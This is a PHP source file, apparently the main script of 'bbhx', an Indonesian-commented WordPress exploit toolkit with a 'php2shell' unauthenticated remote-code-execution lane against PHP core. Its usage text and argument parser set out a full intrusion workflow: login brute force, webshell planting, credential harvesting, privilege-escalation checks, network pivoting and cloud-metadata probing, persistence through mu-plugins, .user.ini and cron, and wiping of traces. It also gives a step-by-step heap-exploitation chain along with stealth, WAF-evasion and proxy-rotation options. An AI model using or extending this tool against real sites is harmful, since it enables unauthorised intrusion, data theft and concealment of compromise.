<?php
/**
 *  bbhx — WordPress Exploit Toolkit + php2shell
 *  =====================================
 *  Konsep: recon WordPress -> cari vuln -> masuk (brute / auth / vuln) -> bbhx (webshell)
 *          atau lane php2shell: PHP core unauth RCE (CVE-2026-109618 / CVE-2026-109619)
 *
 *  Lane   : wp | php2shell  (tanpa argumen -> menu interaktif pilih lane)
 *  Actions: scan | vuln | enum | brute | shell | cmd | panel | info | ls | pull | push | sql | dump | wpadmin | wpusers | wpuserdel | wpplugins | wpplugin | wpthemes | wpposts | wppost | wpconfig | wpcli | harvest | privesc | pivot | persist | cleanup | wipe | upgrade | ics | hfe | stack | php2shell | auto | exploit | selftest
 *
 *  Tema   : blood & neon (banner skull+logo, kotak ACCESS GRANTED/DENIED, ANSI 256-color; matiin pakai --no-color)
 *
 *  Contoh:
 *    php bbhx.php
 *    php bbhx.php wp -u http://site.com
 *    php bbhx.php wp -u http://site.com brute -U admin -P @wordlist.txt
 *    php bbhx.php wp -u http://site.com shell -U admin -P admin123
 *    php bbhx.php wp -u http://site.com cmd --cmd "whoami"
 *    php bbhx.php php2shell -u http://127.0.0.1:18110 --probe
 *    php bbhx.php php2shell -u http://127.0.0.1:18110 --cmd "id>/var/www/html/p1" --fetch /p1
 *    php bbhx.php wp -u http://site.com scan --stealth --proxy http://127.0.0.1:8080 --json
 *    php bbhx.php -u http://site.com scan        (kompatibel lama: lane auto)
 */

// ------------------------------------------------------------------ globals
define('BBHX_VERSION', '3.11.0');

$G = [
    'color' => true,
    'json'  => false,
    'data'  => [],
    'debug' => false,
];

// ------------------------------------------------------------------ modules
// Urut: core -> shell -> recon -> auth -> modul unauth -> login -> acquire -> commands.
// Semua function global; require dulu semua baru main jalan.
require __DIR__ . '/lib/core.php';
require __DIR__ . '/lib/menu.php';
require __DIR__ . '/lib/shell.php';
require __DIR__ . '/lib/recon.php';
require __DIR__ . '/lib/auth.php';
require __DIR__ . '/lib/mod-basic.php';
require __DIR__ . '/lib/mod-pe.php';
require __DIR__ . '/lib/mod-forms.php';
require __DIR__ . '/lib/mod-tec.php';
require __DIR__ . '/lib/mod-activitypub.php';
require __DIR__ . '/lib/mod-gravityforms.php';
require __DIR__ . '/lib/mod-wprocket.php';
require __DIR__ . '/lib/mod-locateandfilter.php';
require __DIR__ . '/lib/mod-icscalendar.php';
require __DIR__ . '/lib/mod-nasa-fonts.php';
require __DIR__ . '/lib/mod-hfe.php';
require __DIR__ . '/lib/mod-stack.php';
require __DIR__ . '/lib/mod-php2shell.php';
require __DIR__ . '/lib/auto.php';
require __DIR__ . '/lib/mod-wp2shell.php';
require __DIR__ . '/lib/login.php';
require __DIR__ . '/lib/acquire.php';
require __DIR__ . '/lib/commands.php';

// ------------------------------------------------------------------ args & main
function usage($lane = null) {
    fwrite(STDOUT, bbhx_banner(true));
    if ($lane === 'php2shell') {
        $t = "  bbhx v" . BBHX_VERSION . " — lane PHP2SHELL (konsep: bbhx)\n" . <<<TXT

  Pemakaian:
    php bbhx.php php2shell -u <url> [options]
    php bbhx.php                       (tanpa argumen -> menu interaktif, pilih lane)

  Target:
    Apache mod_php prefork amd64 build exact. Profil default: php-8.4.26-mod-php-trixie-amd64
    (image stock php:8.4.26-apache, php.ini-production: display_errors=Off, memory_limit=128M,
    post_max_size=8M, session.upload_progress.enabled=On, MaxRequestWorkers 150).
    Build lain ditolak gate profil (offset zif/dtor cuma cocok utk build exact).

  Alur chain (CVE-2026-109618 / CVE-2026-109619):
    gate        fingerprint versi PHP + web server -> cocokkan DB stack -> pilih profil exact-build
    worker pin  tahan N-1 koneksi parsial supaya cuma 1 child Apache yang melayani chain
    A1          multipart chunked nested-OOM -> HTTP 500 (session upload progress nyangkut)
    B1          stale-id OOB read -> Set-Cookie leak heap -> libphp + main chunk
    A2          nested-OOM kedua (cheap_oom)
    B2          fake HashTable + pDestructor=zif_system -> command remote jalan
    proof       --fetch URL dibandingkan baseline sebelum chain (wajib buat klaim sukses)

  Mode:
    (default)   full chain + --cmd + --fetch -> RCE terverifikasi
    --probe     berhenti setelah OOB leak (gate + OOM + leak), tanpa A2/B2/RCE
    tanpa --fetch: cmd tetap dikirim TAPI status blind (ok=false, exit 1) — gak ngaku sukses

  Options:
    -u, --url URL         target (wajib)
        --profile NAMA    pilih profil exact-build (default auto dari versi PHP + Apache)
        --workers N       MaxRequestWorkers prefork utk worker pinning (default 150; 1 = tanpa pin)
        --retries N       jumlah percobaan chain penuh (default 3)
        --probe           berhenti setelah OOM + OOB leak (tanpa A2/B2, tanpa RCE)
        --cmd CMD         command remote (default id; maks 200 byte, tanpa NUL)
        --fetch URL       URL bukti eksekusi (relatif thd target atau absolut; dibandingkan baseline)
        --zif-offset HEX  override offset zif_system (kalibrasi manual)
        --dtor-offset HEX override offset zval_ptr_dtor (kalibrasi manual)
        --htdata-offset HEX override offset fake array di main chunk (kalibrasi manual)
        --force           lanjut walau gate bilang versi PHP sudah dipatched
        --timeout N       timeout HTTP (default 20)
        --proxy/--stealth/--delay/--jitter/--rate/--rotate-ua tetap jalan utk request Http awal (deteksi
                          WP/gate), tapi chain OOM/leak/RCE pakai socket mentah langsung ke target
        --json            output JSON seragam: semua action (termasuk yang gagal / exit awal) cetak satu
                          dokumen {tool, ok, action, lane, target, error, elapsed_ms, http, ...data action}
        --no-color        tanpa warna
        --debug           log debug
    -h, --help            bantuan ini

  Contoh:
    php bbhx.php php2shell -u http://127.0.0.1:18110 --probe
    php bbhx.php php2shell -u http://127.0.0.1:18110 --cmd "id>/var/www/html/p1" --fetch /p1
    php bbhx.php php2shell -u http://127.0.0.1:18110 --workers 1 --retries 2 --probe
    php bbhx.php php2shell -u http://127.0.0.1:18110 --json --probe

TXT;
        fwrite(STDOUT, col($t, 'w') . PHP_EOL);
        return;
    }
    $wpOnly = $lane === 'wp';
    $pem = $wpOnly
        ? "    php bbhx.php wp -u <url> [action] [options]\n    php bbhx.php -u <url> [action] [options]        (kompatibel lama; lane wp auto)\n    php bbhx.php                                    (tanpa argumen -> menu interaktif)"
        : "    php bbhx.php                                    (tanpa argumen -> menu interaktif, pilih lane)\n    php bbhx.php wp -u <url> [action] [options]     lane WordPress\n    php bbhx.php php2shell -u <url> [options]       lane PHP2SHELL (CVE-2026-109618/109619)\n    php bbhx.php -u <url> [action] [options]        kompatibel lama (lane auto)";
    $laneTxt = $wpOnly
        ? "\n  Lane lain:\n    php2shell  PHP core unauth RCE (CVE-2026-109618/109619) — lihat: php bbhx.php php2shell --help"
        : "\n  Lane:\n    wp         WordPress toolkit — recon, vuln, shell, admin, cmd, auto, dll\n    php2shell  PHP core unauth RCE — gate stack + chain A1/B1/A2/B2 (exact-build mod_php)";
    $p2sAct = $wpOnly ? '' : "    php2shell Eksploit CVE-2026-109618/109619 (php2shell, unauth RCE PHP core) — gate stack + chain\n              A1/B1 (OOM + OOB leak libphp/main) + A2/B2 (fake reference -> pDestructor=zif_system)\n              [--profile NAMA] [--workers N] [--retries N] [--probe] [--cmd CMD --fetch URL]\n              lihat detail: php bbhx.php php2shell --help";
    $p2sOpts = '';
    if (!$wpOnly) {
        $p2sOpts = <<<TXT
        --profile NAMA    action php2shell: pilih profil exact-build (default auto dari versi PHP + Apache)
        --workers N       action php2shell: MaxRequestWorkers prefork utk worker pinning (default 150; 1 = tanpa pin)
        --retries N       action php2shell: jumlah percobaan chain penuh (default 3)
        --probe           action php2shell: berhenti setelah OOM + OOB leak (tanpa A2/B2, tanpa RCE)
        --fetch URL       action php2shell: URL yang diisi command -> bukti eksekusi (baseline dibandingkan)
        --zif-offset HEX  action php2shell: override offset zif_system (hanya utk kalibrasi manual)
        --dtor-offset HEX action php2shell: override offset zval_ptr_dtor (hanya utk kalibrasi manual)
        --htdata-offset HEX action php2shell: override offset fake array di main chunk (default profil)
TXT;
    }
    $contohLane = $wpOnly
        ? "    php bbhx.php wp -u http://site.com\n    php bbhx.php wp -u http://site.com auto"
        : "    php bbhx.php\n    php bbhx.php wp -u http://site.com\n    php bbhx.php wp -u http://site.com auto\n    php bbhx.php php2shell -u http://127.0.0.1:18110 --probe\n    php bbhx.php php2shell -u http://127.0.0.1:18110 --cmd \"id>/var/www/html/p1\" --fetch /p1";
    $t = "  bbhx v" . BBHX_VERSION . " — " . ($wpOnly ? "lane WP: WordPress Exploit Toolkit" : "WordPress Exploit Toolkit + php2shell") . " (konsep: bbhx)\n" . <<<TXT

  Pemakaian:
$pem
$laneTxt

  Actions (lane wp):
    scan      Recon lengkap + ringkasan vuln (default)
    vuln      Scan kerentanan (DB CVE bawaan + generic checks)
    enum      Enumerasi mendalam: plugin+versi, theme, user, uploads
    brute     Brute force login (xmlrpc multicall / wp-login)
    shell     Cari & pasang webshell (plugin unauth / login+upload / editor)
    cmd       Jalankan command lewat webshell      --cmd "id" [--cwd DIR]
    panel     URL panel web shell v4 (ber-key: terminal, files, database, PHP, WordPress, info)
    info      Info server + wp-config + bypass lewat shell v4 (JSON diringkas)
    ls        Listing folder remote                --dir DIR
    pull      Download file remote                 --remote PATH [--out FILE]
    push      Upload file lokal ke remote          --local FILE [--remote PATH]
    sql       Query database via wp-config         --sql "SELECT ..."
    dump      Dump database ke file SQL lokal      [--tables a,b] [--out FILE]
    wpadmin   Bikin user WP (default administrator) [--wp-user U] [--wp-pass P] [--wp-role R]
    wpusers   Daftar user WP (id, login, email, roles)
    wpuserdel Hapus user WP                        --wp-user LOGIN | --id N [--reassign ID]
    wpplugins Daftar plugin WP + status aktif
    wpplugin  Aktif/nonaktif/hapus/upload plugin   --op activate|deactivate|delete|upload [--plugin FILE] [--local ZIP]
    wpthemes  Daftar theme WP + theme aktif
    wpposts   Daftar post/page/media WP            [--type post|page|attachment|any] [--status any] [--limit N] [--search Q]
    wppost    Bikin/ubah/hapus post WP             --op create|update|delete [--id N] [--title T] [--content C|--local FILE] [--status publish] [--type post]
    wpconfig  Lihat/ubah define wp-config.php      [--set NAMA=NILAI] [--restore]
    wpcli     Jalankan WP-CLI di target            --cmd "plugin list"
    harvest   Kumpulin kredensial: wp-config/DB hash+option, .env, .git, key, backup, log, env var
    privesc   Checklist naik hak: sudo, SUID/SGID, getcap, cron writable, docker.sock, shadow, env
    pivot     Portscan loopback/gateway + banner + metadata cloud + container
              [--hosts h1,h2] [--ports p1,p2] [--no-meta]
    persist   Tanam persistensi: mu-plugin + drop-in + .user.ini + cron  [--op mu,dropin,ini,cron] [--dir PATH]
    cleanup   Bersihin jejak: persist, wp-config, user bbhx*/wp_svc*, komentar bbhx*  [--force] [--paths f1,f2]
    wipe      cleanup + hapus file shell sendiri  [--force]
    upgrade   Upgrade shell lama di target jadi shell v4 (kunci baru)
    ics       ICS Calendar <= 12.3.2 unauth AJAX args injection (SSRF/feed + opsi)
              [--page PATH] [--args-key HEX] [--view V] [--title T] [--ics-url URL] [--overwrite]
    hfe       Probe read-only Header Footer Elementor <= 2.9.9 (WPSEC-2026-6703 shortcode exec via search)
    stack     Fingerprint WP core / PHP / web server + cocokkan DB CVE stack (tanpa plugin)
$p2sAct
    auto      FULL AUTO: scan -> plan -> inject (shell/admin/reset/info) -> info -> cmd -> laporan
              [--only a,b] [--skip a,b] [--dry-run] [--auto-cmd CMD] [--shell-url URL]
              default AMAN (non-destruktif); opt-in:
              [--auto-full]      kumpulin kandidat shell -> pilih terbaik -> upgrade v4 -> harvest
                                 -> wpadmin -> persist (default mu) -> dump (kalau --out/--tables) -> cmd
              [--auto-cleanup]   bersihin jejak di akhir (cleanup --force)
              [--auto-wipe]      cleanup + hapus shell sendiri + kandidat shell lain (wipe --force)
              [--no-fallback]    matiin fallback cross-lane (wp <-> php2shell)
    exploit   alias dari auto (scan + inject sekaligus)
    selftest  Tes internal tool

  Options:
    -u, --url URL         target WordPress (wajib)
        --path /blog      kalau WP tidak di root
    -U, --user U1,U2      username (boleh @file.txt)
    -P, --pass P1,P2      password  (boleh @file.txt)
        --cmd CMD         command untuk action cmd
        --cwd DIR         working dir untuk command (action cmd)
        --sql QUERY       query SQL (action sql)
        --dir DIR         folder remote (action ls; default: cwd shell)
        --remote PATH     path file remote (pull: sumber; push: tujuan)
        --local FILE      file lokal (action push)
        --out FILE        file lokal hasil pull / dump
        --tables a,b      dump: subset tabel (default semua)
        --key KEY         kunci panel shell v3/v4 (kalau tidak ada di state)
        --force           upgrade: tulis ulang walau sudah v4 (kunci baru)
        --wp-user LOGIN   wpadmin/wpuserdel: login (wpadmin default acak bbhx_<hex>)
        --wp-pass PASS    wpadmin: password (default acak)
        --wp-email EMAIL  wpadmin: email (default <login>@<host>.local)
        --wp-role ROLE    wpadmin: role (default administrator)
        --op OP           wpplugin: activate|deactivate|delete|upload; wppost: create|update|delete;
                          persist: mode persistensi (default mu,dropin,ini,cron)
        --plugin FILE     wpplugin: file relatif thd wp-content/plugins (lihat wpplugins)
        --type T          wpposts/wppost: post_type (post|page|attachment|any; default post)
        --status S        wpposts/wppost: status (default wpposts: any; wppost create: publish)
        --limit N         wpposts: jumlah maks (default 50)
        --search Q        wpposts: cari judul/konten
        --title T         wppost: judul
        --content C       wppost: konten (atau --local FILE)
        --id N            wppost update/delete, wpuserdel: ID
        --reassign ID     wpuserdel: pindahkan konten ke user ID (default konten ikut dihapus)
        --set NAMA=NILAI  wpconfig: ganti/tambah define() (backup .bbhx-bak sekali)
        --restore         wpconfig: balikin dari backup .bbhx-bak
        --hosts h1,h2     pivot: host/IP tambahan yang di-scan selain loopback/gateway
        --ports p1,p2     pivot: daftar port yang di-scan (default 34 port umum)
        --no-meta         pivot: skip probing metadata cloud
        --paths f1,f2     cleanup/wipe: file ekstra yang ikut dihapus
        --shell-name N    nama webshell (default: bbhx.php)
        --shell-url URL   pakai shell yang sudah ada
        --timeout N       timeout HTTP (default 20)
        --ua STRING       custom user agent (menang atas --rotate-ua)
        --proxy URL       HTTP/SOCKS proxy buat semua request target (http://host:port, socks5://host:port,
                          boleh http://user:pass@host:port). Berlaku utk modul yang lewat Http (lane wp, stack);
                          chain php2shell pakai socket mentah langsung ke target (proxy gak dipakai).
                          Boleh juga --proxy @file (baca pool dari file, satu proxy per baris)
        --proxies FILE    file proxy pool (satu per baris, # komentar). Rotasi round-robin antar proxy;
                          proxy yang kena WAF / konek gagal di-cooldown lalu pindah ke berikutnya
        --proxy-cooldown SEC  cooldown dasar proxy setelah kena WAF (default 60 dtk, berlipat per streak)
        --waf-retries N   retry otomatis kalau kena WAF/challenge/429 (default 2; 0 = tanpa retry)
        --waf-backoff MS  backoff dasar retry WAF (default 500ms, eksponensial + jitter + Retry-After)
        --stealth         preset stealth: delay 60ms + jitter 300ms + rotasi UA + header browser
        --delay MS        jeda tetap antar request HTTP (ms; default 0)
        --jitter MS       tambahan jeda acak 0..MS ms tiap request (default 0)
        --rate N          batas maksimal N request/detik (min interval 1000/N ms; 0 = off)
        --rotate-ua       ganti User-Agent acak dari pool tiap request
        --pe-max N        batas probe timing utk cari nama file Elementor Forms (default 150000)
        --pe-conc N       koneksi paralel saat probe timing (default 40)
        --pe-time SEC     batas waktu pencarian nama file via timing (default 180)
        --pe-alt          versi > 4.2.2 (patched): coba ekstensi php8/php9/php10 di field file_types longgar
        --ap-url URL      payload server manual buat modul ActivityPub (default: server bbhx sendiri,
                          port 8080/80 — target harus bisa nge-reach mesin bbhx)
        --wpr-url URL     payload server TLS manual buat modul WP Rocket (default: server bbhx sendiri,
                          port 443/8080/80 + cert self-signed — target harus bisa nge-reach mesin bbhx)
        --page PATH       action ics: halaman berisi kalender (default /)
        --args-key HEX    action ics: paksa data-args key (default: auto dari HTML halaman)
        --view V          action ics: view calendar yang di-inject (default month)
        --ics-url URL     action ics: feed ICS external yang di-inject sbg url (SSRF/konten)
        --overwrite       action ics: demo timpa opsi r34ics_ajax_args_<args-key> (print+ajax_key)
$p2sOpts
        --only a,b        action auto/exploit: cuma vektor slug ini (mis. locateandfilter,ics-calendar,wp2shell,flozen-theme,zella-theme)
        --skip a,b        action auto/exploit: lewati vektor slug ini (mis. gravityforms,wp-rocket)
        --dry-run         action auto/exploit: scan + plan doang, gak inject
        --auto-cmd CMD    action auto/exploit: command yang dijalanin setelah shell dapat (default whoami)
        --auto-full       action auto/exploit: mode galak (koleksi kandidat, upgrade v4, harvest, wpadmin, persist, dump)
        --auto-cleanup    action auto/exploit: cleanup --force di akhir (hapus persist/user/komentar bbhx*)
        --auto-wipe       action auto/exploit: cleanup + wipe --force di akhir (shell sendiri + kandidat lain)
        --no-fallback     action auto/exploit/php2shell: matiin fallback cross-lane (wp <-> php2shell)
        --json            output JSON seragam: semua action (termasuk yang gagal / exit awal) cetak satu
                          dokumen {tool, ok, action, lane, target, error, elapsed_ms, http, ...data action}
        --no-color        tanpa warna
        --debug           log debug
    -h, --help            bantuan ini

  Contoh:
$contohLane
    php bbhx.php -u http://site.com
    php bbhx.php -u http://site.com --path /blog vuln
    php bbhx.php -u http://site.com brute -U admin -P @wordlist.txt
    php bbhx.php -u http://site.com shell -U admin -P admin123
    php bbhx.php -u http://site.com cmd --cmd "whoami"
    php bbhx.php -u http://site.com panel
    php bbhx.php -u http://site.com sql --sql "SELECT user_login,user_email FROM wp_users"
    php bbhx.php -u http://site.com pull --remote /var/www/html/wp-config.php --out wp-config.php
    php bbhx.php -u http://site.com dump --out db.sql
    php bbhx.php -u http://site.com wpadmin
    php bbhx.php -u http://site.com wpplugin --op activate --plugin hello.php
    php bbhx.php -u http://site.com wpposts --type page --limit 20
    php bbhx.php -u http://site.com wpconfig --set WP_DEBUG=false
    php bbhx.php -u http://site.com wpcli --cmd "plugin list"
    php bbhx.php -u http://site.com upgrade
    php bbhx.php -u http://site.com auto
    php bbhx.php -u http://site.com auto --dry-run
    php bbhx.php -u http://site.com auto --only locateandfilter --auto-cmd "id"
    php bbhx.php -u http://site.com auto --auto-full --auto-cleanup
    php bbhx.php -u http://site.com auto --auto-full --auto-wipe --no-fallback
    php bbhx.php -u http://site.com exploit -U admin -P admin123
    php bbhx.php -u http://site.com php2shell --probe
    php bbhx.php -u http://site.com php2shell --cmd "id>/var/www/html/p1" --fetch /p1

TXT;
    fwrite(STDOUT, col($t, 'w') . PHP_EOL);
}

function parse_args(array $argv) {
    $opts = [
        'url' => null, 'path' => '', 'action' => null,
        'lane' => null, 'lane_conflict' => false,
        'cmd' => null, 'shell' => 'bbhx.php', 'shell_url' => null,
        'cwd' => null, 'sql' => null, 'dir' => null, 'local' => null, 'remote' => null, 'out' => null,
        'tables' => null, 'key' => null, 'force' => false,
        'wp_user' => null, 'wp_pass' => null, 'wp_email' => null, 'wp_role' => null,
        'op' => null, 'plugin' => null, 'type' => null, 'status' => null, 'limit' => null, 'search' => null,
        'title' => null, 'content' => null, 'id' => null, 'reassign' => null, 'set' => null, 'restore' => false,
        'users' => [], 'pass' => [],
        'timeout' => 20, 'ua' => '',
        'proxy' => null, 'proxies' => null, 'proxy_cooldown' => null, 'waf_retries' => null, 'waf_backoff' => null,
        'stealth' => false, 'delay' => null, 'jitter' => null, 'rate' => null, 'rotate_ua' => false,
        'json' => false, 'color' => true, 'debug' => false, 'help' => false,
        'pe_max' => 150000, 'pe_conc' => 40, 'pe_time' => 180, 'pe_alt' => false,
        'ap_url' => null, 'wpr_url' => null,
        'args_key' => null, 'ics_url' => null, 'ics_overwrite' => false, 'page' => null, 'view' => null,
        'hosts' => null, 'ports' => null, 'no_meta' => false, 'paths' => null,
        'only' => null, 'skip' => null, 'auto_cmd' => null, 'dry_run' => false,
        'auto_full' => false, 'auto_cleanup' => false, 'auto_wipe' => false, 'no_fallback' => false,
        'profile' => null, 'workers' => null, 'retries' => 3, 'probe' => false, 'fetch' => null,
        'zif_offset' => null, 'dtor_offset' => null, 'htdata_offset' => null,
    ];
    $actions = ['scan', 'vuln', 'enum', 'brute', 'shell', 'cmd', 'panel', 'info', 'ls', 'pull', 'push', 'sql', 'dump',
        'wpadmin', 'wpusers', 'wpuserdel', 'wpplugins', 'wpplugin', 'wpthemes', 'wpposts', 'wppost', 'wpconfig', 'wpcli',
        'harvest', 'privesc', 'pivot', 'persist', 'cleanup', 'wipe',
        'upgrade', 'ics', 'hfe', 'stack', 'php2shell', 'auto', 'exploit', 'selftest'];
    $i = 1; $n = count($argv);
    while ($i < $n) {
        $a = $argv[$i];
        if ($a === '-h' || $a === '--help') { $opts['help'] = true; }
        elseif ($a === '-u' || $a === '--url') { $opts['url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--path') { $opts['path'] = rtrim((string) ($argv[++$i] ?? ''), '/'); }
        elseif ($a === '-U' || $a === '--user') { $opts['users'] = array_merge($opts['users'], arr($argv[++$i] ?? '')); }
        elseif ($a === '-P' || $a === '--pass') { $opts['pass'] = array_merge($opts['pass'], arr($argv[++$i] ?? '')); }
        elseif ($a === '--cmd') { $opts['cmd'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--cwd') { $opts['cwd'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--sql') { $opts['sql'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--dir') { $opts['dir'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--local') { $opts['local'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--remote') { $opts['remote'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--out') { $opts['out'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--tables') { $opts['tables'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--key') { $opts['key'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--force') { $opts['force'] = true; }
        elseif ($a === '--wp-user') { $opts['wp_user'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--wp-pass') { $opts['wp_pass'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--wp-email') { $opts['wp_email'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--wp-role') { $opts['wp_role'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--op') { $opts['op'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--plugin') { $opts['plugin'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--type') { $opts['type'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--status') { $opts['status'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--limit') { $opts['limit'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--search') { $opts['search'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--title') { $opts['title'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--content') { $opts['content'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--id') { $opts['id'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--reassign') { $opts['reassign'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--set') { $opts['set'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--restore') { $opts['restore'] = true; }
        elseif ($a === '--hosts') { $opts['hosts'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--ports') { $opts['ports'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--no-meta') { $opts['no_meta'] = true; }
        elseif ($a === '--paths') { $opts['paths'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--shell-name') { $opts['shell'] = (string) ($argv[++$i] ?? 'bbhx.php'); }
        elseif ($a === '--shell-url') { $opts['shell_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--timeout') { $opts['timeout'] = (int) ($argv[++$i] ?? 20); }
        elseif ($a === '--ua') { $opts['ua'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--pe-max') { $opts['pe_max'] = (int) ($argv[++$i] ?? 150000); }
        elseif ($a === '--pe-conc') { $opts['pe_conc'] = (int) ($argv[++$i] ?? 40); }
        elseif ($a === '--pe-time') { $opts['pe_time'] = (int) ($argv[++$i] ?? 180); }
        elseif ($a === '--pe-alt') { $opts['pe_alt'] = true; }
        elseif ($a === '--ap-url') { $opts['ap_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--wpr-url') { $opts['wpr_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--page') { $opts['page'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--args-key') { $opts['args_key'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--view') { $opts['view'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--ics-url') { $opts['ics_url'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--overwrite') { $opts['ics_overwrite'] = true; }
        elseif ($a === '--only') { $opts['only'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--skip') { $opts['skip'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--auto-cmd') { $opts['auto_cmd'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--dry-run') { $opts['dry_run'] = true; }
        elseif ($a === '--auto-full') { $opts['auto_full'] = true; }
        elseif ($a === '--auto-cleanup') { $opts['auto_cleanup'] = true; }
        elseif ($a === '--auto-wipe') { $opts['auto_wipe'] = true; }
        elseif ($a === '--no-fallback') { $opts['no_fallback'] = true; }
        elseif ($a === '--profile') { $opts['profile'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--workers') { $opts['workers'] = (int) ($argv[++$i] ?? 150); }
        elseif ($a === '--retries') { $opts['retries'] = (int) ($argv[++$i] ?? 3); }
        elseif ($a === '--probe') { $opts['probe'] = true; }
        elseif ($a === '--fetch') { $opts['fetch'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--zif-offset') { $opts['zif_offset'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--dtor-offset') { $opts['dtor_offset'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--htdata-offset') { $opts['htdata_offset'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--proxy') { $opts['proxy'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--proxies') { $opts['proxies'] = (string) ($argv[++$i] ?? ''); }
        elseif ($a === '--proxy-cooldown') { $opts['proxy_cooldown'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--waf-retries') { $opts['waf_retries'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--waf-backoff') { $opts['waf_backoff'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--stealth') { $opts['stealth'] = true; }
        elseif ($a === '--delay') { $opts['delay'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--jitter') { $opts['jitter'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--rate') { $opts['rate'] = (int) ($argv[++$i] ?? 0); }
        elseif ($a === '--rotate-ua') { $opts['rotate_ua'] = true; }
        elseif ($a === '--json') { $opts['json'] = true; }
        elseif ($a === '--no-color') { $opts['color'] = false; }
        elseif ($a === '--debug') { $opts['debug'] = true; }
        // token lane: `wp` | `php2shell` (boleh di posisi mana aja; action tetap diselesaikan bbhx_lane_resolve)
        elseif ($a === 'wp' || $a === 'php2shell') {
            $want = $a;
            if ($opts['lane'] !== null && $opts['lane'] !== $want) $opts['lane_conflict'] = true;
            elseif ($opts['lane'] === null) $opts['lane'] = $want;
        }
        elseif (in_array($a, $actions, true)) { $opts['action'] = $a; }
        elseif (starts_with($a, '-')) { fwrite(STDERR, "option tidak dikenal: $a\n"); exit(1); }
        else { $opts['url'] = $opts['url'] ?: $a; }
        $i++;
    }
    return $opts;
}

$opts = parse_args($argv);
$G['t_start'] = microtime(true);
$G['color'] = $opts['color'] && getenv('NO_COLOR') === false;
$G['json'] = $opts['json'];
$G['debug'] = $opts['debug'];
$G['last_bad'] = null;
$G['http_last_error'] = null;

if ($opts['help']) {
    usage($opts['lane'] ?? null);
    exit(0);
}

// tanpa argumen (atau cuma flag UI / token lane: `php bbhx.php [--no-color] [wp|php2shell]`) -> menu interaktif
$uiOnly = true;
for ($i = 1; $i < count($argv); $i++) {
    if (!in_array($argv[$i], ['--no-color', '--debug'], true)) { $uiOnly = false; break; }
}
$interactive = !$G['json'] && ($uiOnly
    || (!$opts['url'] && $opts['action'] === null && $opts['lane'] !== null && empty($opts['lane_conflict'])));
if ($interactive) {
    fwrite(STDOUT, bbhx_banner(false));
    $opts = bbhx_interactive($opts, $opts['lane']);
}

$rl = bbhx_lane_resolve($opts);
if (empty($rl['ok'])) {
    if ($G['json']) {
        $G['json_ctx'] = ['action' => $opts['action'], 'lane' => $opts['lane'], 'target' => $opts['url'], 'error' => $rl['error'], 'fail' => true];
        bbhx_json_emit();
        exit(1);
    }
    fwrite(STDERR, 'lane error: ' . $rl['error'] . PHP_EOL);
    fwrite(STDERR, 'lihat: php bbhx.php --help | php bbhx.php wp --help | php bbhx.php php2shell --help' . PHP_EOL);
    exit(1);
}
$opts['lane'] = $rl['lane'];
$opts['action'] = $rl['action'];
$G['json_ctx'] = ['action' => $opts['action'], 'lane' => $opts['lane'], 'target' => null, 'error' => null, 'fail' => false];

// validasi --proxy / --proxies sebelum request apapun
$proxyErr = bbhx_proxy_validate_opts($opts);
if ($proxyErr !== null) {
    $msg = 'proxy tidak valid: ' . $proxyErr . ' (contoh: http://127.0.0.1:8080 atau socks5://127.0.0.1:1080)';
    if ($G['json']) { bbhx_json_fail($msg); bbhx_json_emit(); exit(1); }
    fwrite(STDERR, $msg . PHP_EOL);
    exit(1);
}

if (!$opts['url'] && $opts['action'] !== 'selftest') {
    if ($G['json']) {
        bbhx_json_fail('url wajib (-u URL) buat action ' . $opts['action']);
        bbhx_json_emit();
        exit(1);
    }
    usage($opts['lane']);
    exit(1);
}

$G['http'] = bbhx_stealth_cfg($opts);

$url = (string) $opts['url'];
